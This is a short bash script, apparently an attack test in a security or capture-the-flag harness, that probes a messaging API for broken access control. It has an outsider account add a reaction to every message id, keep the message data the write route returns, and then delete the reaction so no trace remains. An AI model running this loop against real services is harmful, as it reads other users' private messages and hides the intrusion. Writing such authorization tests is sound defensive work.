#!/usr/bin/env bash
# Attack: use a write route as a read.
#
# POST /api/messages/{id}/reactions answers with data about the message (the
# reaction list, and in some apps the whole message). Write routes are often
# guarded less carefully than reads. The outsider adds a reaction to every
# message id, keeps whatever comes back, and removes its own reaction again so
# nothing is left behind.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider)
for m in $(message_ids "$t"); do
  api "$t" POST "/api/messages/$m/reactions" '{"emoji":"eyes"}'
  api "$t" DELETE "/api/messages/$m/reactions/eyes"
done | flags
